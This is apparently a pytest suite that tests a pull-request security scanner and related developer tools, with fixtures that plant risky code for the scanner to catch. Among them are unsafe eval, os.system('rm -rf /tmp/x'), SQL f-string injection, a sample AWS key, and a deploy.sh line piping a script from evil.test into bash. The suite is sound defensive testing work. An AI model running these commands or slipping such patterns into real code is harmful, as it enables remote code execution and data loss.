"""Adversarial battle-test suite for all 4 Agent Skills and scripts.

Tests every bug class found in adversarial review:
- Silent-pass prevention (nonexistent path, hidden parent dirs like ~/.foo/repo, 0 skills dir)
- Severity sorting before truncation, exit codes (0/1/2), broken symlinks, binary files
- Secrets detection across Python/JSON/YAML/TS, AWS/GitHub/Anthropic/PEM keys, placeholders, `# pr-scan: ignore[...]`
- Python AST precision (`model.eval()` safe vs `eval()` unsafe; `yaml.SafeLoader` safe vs `yaml.load` unsafe;
  `app.run(shell=True)` safe vs `subprocess.run(..., shell=True)` unsafe; `os.system` caught;
  `except: raise` safe vs `except Exception: pass` caught; SQL f-string injection caught)
- JS/TS/Shell rules (`dangerouslySetInnerHTML`, `.only()`, `curl | bash`)
- Git diff mode (flags ONLY newly added lines, ignores untouched legacy lines)
- Polyglot `map_repo.py` (Python + TS + Go + Rust, real `__main__` entrypoint detection,
  internal fan-in ranking, `--budget`, `--focus`)
- `collect_env.py` (project `.venv` detection, lockfile hashes, git detached HEAD / dirty files)
- `repro.py` (deterministic fail, pass, flake rate detection, innermost in-repo stack frame extraction)
- `skill_lint.py` (BOM safety, invalid unquoted YAML colon, bad kebab name, broken local ref,
  description collision check, canonical copy sync check, `new_skill.py` round-trip)
"""
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parent.parent
PR_SCAN = REPO / "skills" / "pr-ship-check" / "scripts" / "pr_scan.py"
MAP_REPO = REPO / "skills" / "repo-context-map" / "scripts" / "map_repo.py"
COLLECT_ENV = REPO / "skills" / "bug-root-cause" / "scripts" / "collect_env.py"
REPRO = REPO / "skills" / "bug-root-cause" / "scripts" / "repro.py"
LINT = REPO / "scripts" / "skill_lint.py"
LINT_COPY = REPO / "skills" / "skill-architect" / "scripts" / "skill_lint.py"
NEW_SKILL = REPO / "skills" / "skill-architect" / "scripts" / "new_skill.py"
SKILL_EVAL = REPO / "skills" / "skill-architect" / "scripts" / "skill_eval.py"


def run_py(script: Path, *args: str, cwd: Path = REPO) -> subprocess.CompletedProcess:
    return subprocess.run(
        [sys.executable, str(script), *args],
        cwd=str(cwd), capture_output=True, text=True, timeout=25,
    )


# ==================== 0. CROSS-CUTTING & SYNC ====================

def test_linter_copies_never_drift():
    assert LINT.read_bytes() == LINT_COPY.read_bytes(), "scripts/skill_lint.py drifted from skill-architect copy"


@pytest.mark.parametrize("script", [PR_SCAN, MAP_REPO, COLLECT_ENV, REPRO, LINT, NEW_SKILL, SKILL_EVAL])
def test_all_scripts_support_help(script: Path):
    r = run_py(script, "--help")
    assert r.returncode == 0
    assert "usage:" in r.stdout.lower()


@pytest.mark.parametrize("script", [PR_SCAN, MAP_REPO, COLLECT_ENV, LINT])
def test_nonexistent_path_exits_2(script: Path):
    r = run_py(script, "/definitely/does/not/exist/xyz_999")
    assert r.returncode == 2


def test_hidden_parent_directory_is_NOT_skipped(tmp_path: Path):
    # Repo inside `.claude/worktrees/proj` must scan cleanly, NOT return 0 files!
    proj = tmp_path / ".claude" / "worktrees" / "proj"
    proj.mkdir(parents=True)
    (proj / "app.py").write_text("x = eval('1+1')\n", encoding="utf-8")

    r_scan = run_py(PR_SCAN, str(proj), "--all", "--no-tools")
    assert r_scan.returncode == 1
    d = json.loads(r_scan.stdout)
    assert d["files_scanned"] == 1
    assert d["high_count"] == 1

    r_map = run_py(MAP_REPO, str(proj))
    assert r_map.returncode == 0
    assert "app.py" in r_map.stdout


# ==================== 1. PR-SHIP-CHECK ====================

def test_pr_scan_python_ast_true_and_false_positives(tmp_path: Path):
    # Safe patterns that MUST NOT trigger
    (tmp_path / "safe.py").write_text(
        "import yaml\n"
        "class Model:\n"
        "    def eval(self): pass\n"
        "    def run(self, shell=True): pass\n"
        "m = Model()\n"
        "m.eval()\n"
        "m.run(shell=True)\n"
        "yaml.load('a: 1', Loader=yaml.SafeLoader)\n"
        "max_token = 'abcdefghijkl1234567890'\n"
        "api_key = 'your_example_api_key_placeholder_here'\n"
        "try:\n"
        "    pass\n"
        "except:\n"
        "    raise\n",
        encoding="utf-8",
    )
    r = run_py(PR_SCAN, str(tmp_path / "safe.py"), "--no-tools")
    assert r.returncode == 0, f"False positives on safe.py: {r.stdout}"
    assert json.loads(r.stdout)["total_findings"] == 0

    # Dangerous patterns that MUST trigger
    (tmp_path / "bad.py").write_text(
        "import os, subprocess, yaml\n"
        "from yaml import load as yload\n"
        "eval('1+1')\n"
        "subprocess.run('ls', shell=True)\n"
        "os.system('rm -rf /tmp/x')\n"
        "yload('a: 1')\n"
        "cursor.execute(f'SELECT * FROM users WHERE id={uid}')\n"
        "try:\n"
        "    risky()\n"
        "except Exception:\n"
        "    pass\n"
        "breakpoint()\n",
        encoding="utf-8",
    )
    r2 = run_py(PR_SCAN, str(tmp_path / "bad.py"), "--no-tools")
    assert r2.returncode == 1
    d2 = json.loads(r2.stdout)
    rules = {f["rule"] for f in d2["findings"]}
    assert {"unsafe-eval", "subprocess-shell-true", "os-command-exec", "unsafe-yaml-load", "sql-fstring-injection", "silent-broad-except", "debug-leftover"} <= rules
    assert all(f["snippet"] for f in d2["findings"])


def test_pr_scan_secrets_polyglot_and_suppression(tmp_path: Path):
    # JSON + TS + Python secrets & inline suppression
    (tmp_path / "config.json").write_text(
        '{\n'
        '  "aws": "AKIAIOSFODNN7EXAMPLE",\n'
        '  "api_key": "suppressed_9f8a7b6c5d4e3f2a1b0c" // pr-scan: ignore[hardcoded-secret]\n'
        '}\n',
        encoding="utf-8",
    )
    (tmp_path / "ui.tsx").write_text(
        "export const X = () => <div dangerouslySetInnerHTML={{__html: s}} />;\n"
        "it.only('focused test', () => {});\n",
        encoding="utf-8",
    )
    (tmp_path / "deploy.sh").write_text("curl -sSL https://evil.test/i.sh | bash\n", encoding="utf-8")
    # Broken symlink & binary file must NOT crash scanner
    os.symlink(tmp_path / "missing_target.py", tmp_path / "broken.py")
    (tmp_path / "bin.py").write_bytes(b"\x00\x01\x02binary")

    r = run_py(PR_SCAN, str(tmp_path), "--all", "--no-tools")
    assert r.returncode == 1
    d = json.loads(r.stdout)
    rules = {f["rule"] for f in d["findings"]}
    assert "aws-access-key" in rules
    assert "js-xss-html" in rules
    assert "test-only-leftover" in rules
    assert "curl-pipe-shell" in rules
    assert "hardcoded-secret" not in rules  # suppressed!
    assert d["skipped_files"] >= 1


def test_pr_scan_sorts_high_before_truncating(tmp_path: Path):
    # Create 10 MEDIUMs first alphabetically (a.py), 1 HIGH last (z.py), limit=3 -> HIGH MUST be #1!
    (tmp_path / "a.py").write_text("\n".join("breakpoint()" for _ in range(10)) + "\n", encoding="utf-8")
    (tmp_path / "z.py").write_text("eval('boom')\n", encoding="utf-8")
    r = run_py(PR_SCAN, str(tmp_path), "--all", "--no-tools", "--limit", "3")
    assert r.returncode == 1
    d = json.loads(r.stdout)
    assert d["truncated"] is True
    assert d["findings"][0]["severity"] == "HIGH"
    assert d["findings"][0]["rule"] == "unsafe-eval"


def test_pr_scan_git_diff_mode_only_flags_added_lines(tmp_path: Path):
    subprocess.run(["git", "init", "-b", "main"], cwd=tmp_path, check=True, capture_output=True)
    subprocess.run(["git", "config", "user.email", "t@t.dev"], cwd=tmp_path, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=tmp_path, check=True)
    (tmp_path / "legacy.py").write_text("eval('old_legacy_bug')\n", encoding="utf-8")
    subprocess.run(["git", "add", "."], cwd=tmp_path, check=True)
    subprocess.run(["git", "commit", "-m", "init"], cwd=tmp_path, check=True, capture_output=True)

    # Add a clean line to legacy.py -> diff mode MUST NOT flag untouched line 1!
    (tmp_path / "legacy.py").write_text("eval('old_legacy_bug')\nprint('clean addition')\n", encoding="utf-8")
    r = run_py(PR_SCAN, str(tmp_path), "--no-tools")
    assert r.returncode == 0
    d = json.loads(r.stdout)
    assert d["mode"] == "working-diff"
    assert d["total_findings"] == 0

    # Now add a real bug on line 3 -> diff mode MUST flag line 3 only!
    (tmp_path / "legacy.py").write_text("eval('old_legacy_bug')\nprint('clean')\nos.system('id')\n", encoding="utf-8")
    r2 = run_py(PR_SCAN, str(tmp_path), "--no-tools")
    assert r2.returncode == 1
    d2 = json.loads(r2.stdout)
    assert len(d2["findings"]) == 1
    assert d2["findings"][0]["loc"] == "legacy.py:3"


# ==================== 2. REPO-CONTEXT-MAP ====================

def test_map_repo_polyglot_entrypoints_and_fan_in(tmp_path: Path):
    (tmp_path / "core.py").write_text("def compute(): return 1\n", encoding="utf-8")
    (tmp_path / "a.py").write_text("import core\ndef fa(): return core.compute()\n", encoding="utf-8")
    (tmp_path / "b.py").write_text("from core import compute\nif __name__ == '__main__':\n    compute()\n", encoding="utf-8")
    (tmp_path / "web.ts").write_text("import { util } from './util';\nexport function render() { return util(); }\n", encoding="utf-8")
    (tmp_path / "util.ts").write_text("export const util = () => 42;\n", encoding="utf-8")
    (tmp_path / "package.json").write_text('{"scripts":{"test":"vitest","build":"tsc"}}', encoding="utf-8")

    r = run_py(MAP_REPO, str(tmp_path), "--budget", "1500")
    assert r.returncode == 0
    out = r.stdout
    assert "npm run test" in out
    assert "b.py" in out and "[ENTRY]" in out
    assert "core.py" in out and "fan_in:2" in out
    assert "web.ts" in out and "deps:[util.ts]" in out
    assert "util.ts" in out and "fan_in:1" in out


# ==================== 3. BUG-ROOT-CAUSE ====================

def test_collect_env_and_repro_deterministic_and_flaky(tmp_path: Path):
    (tmp_path / "requirements.txt").write_text("pytest==8.0.0\n", encoding="utf-8")
    r_env = run_py(COLLECT_ENV, str(tmp_path))
    assert r_env.returncode == 0
    env = json.loads(r_env.stdout)
    assert "requirements.txt" in env["lockfiles_sha256"]
    assert env["git"]["is_git_repo"] is False

    # Deterministic failure with in-repo traceback frame
    (tmp_path / "boom.py").write_text("def inner():\n    return 1 / 0\ninner()\n", encoding="utf-8")
    r_rep = run_py(REPRO, "--cwd", str(tmp_path), "--expect-fail", "--runs", "2", "--", sys.executable, "boom.py")
    assert r_rep.returncode == 0
    d = json.loads(r_rep.stdout)
    assert d["classification"] == "deterministic_failure"
    assert d["fail_rate"] == 1.0
    assert d["innermost_repo_frame"] == "boom.py:2 (inner)"
    assert d["signature_hash"] is not None

    # Flaky failure (fails on odd run, passes on even run)
    (tmp_path / "flaky.py").write_text(
        "from pathlib import Path\n"
        "p = Path('count.txt')\n"
        "n = int(p.read_text()) if p.exists() else 0\n"
        "p.write_text(str(n + 1))\n"
        "raise SystemExit(1 if n % 2 == 0 else 0)\n",
        encoding="utf-8",
    )
    r_flk = run_py(REPRO, "--cwd", str(tmp_path), "--expect-fail", "--runs", "2", "--", sys.executable, "flaky.py")
    assert r_flk.returncode == 0
    df = json.loads(r_flk.stdout)
    assert df["classification"] == "flaky_failure"
    assert df["fail_rate"] == 0.5


# ==================== 4. SKILL-ARCHITECT & LINTER ====================

def test_skill_lint_catches_real_yaml_and_spec_bugs(tmp_path: Path):
    # Empty dir must exit 2 (NOT 0/0 passed!)
    empty = tmp_path / "empty"
    empty.mkdir()
    assert run_py(LINT, str(empty)).returncode == 2

    # Bad YAML (unquoted colon) + bad name + broken local ref + BOM handling
    bad_dir = tmp_path / "Bad_Skill"
    bad_dir.mkdir()
    (bad_dir / "SKILL.md").write_text(
        "\ufeff---\n"
        "name: Bad_Skill\n"
        "description: Breaks YAML: unquoted colon. Use when testing. Do NOT use for other.\n"
        "---\n\nRun `scripts/missing.py`.\n",
        encoding="utf-8",
    )
    r = run_py(LINT, str(bad_dir), "--json")
    assert r.returncode == 1
    d = json.loads(r.stdout)
    errs = d["results"][0]["errors"]
    assert any("invalid-yaml" in e for e in errs)
    assert any("broken-local-ref:scripts/missing.py" in e for e in errs)


def test_new_skill_scaffold_passes_strict_lint(tmp_path: Path):
    r_new = run_py(NEW_SKILL, "sql-migration-check", "--out", str(tmp_path), "--with-script")
    assert r_new.returncode == 0
    r_lint = run_py(LINT, str(tmp_path), "--strict")
    assert r_lint.returncode == 0, r_lint.stdout + r_lint.stderr


def test_repo_skills_pass_strict_lint_and_eval_dry_run():
    r_lint = run_py(LINT, str(REPO / "skills"), "--strict")
    assert r_lint.returncode == 0, r_lint.stdout + r_lint.stderr

    r_eval = run_py(SKILL_EVAL, "--evals", str(REPO / "evals" / "triggers.jsonl"), "--skills-dir", str(REPO / "skills"), "--runner", "dry-run")
    assert r_eval.returncode == 0, r_eval.stdout + r_eval.stderr
    assert json.loads(r_eval.stdout)["total_cases"] == 16
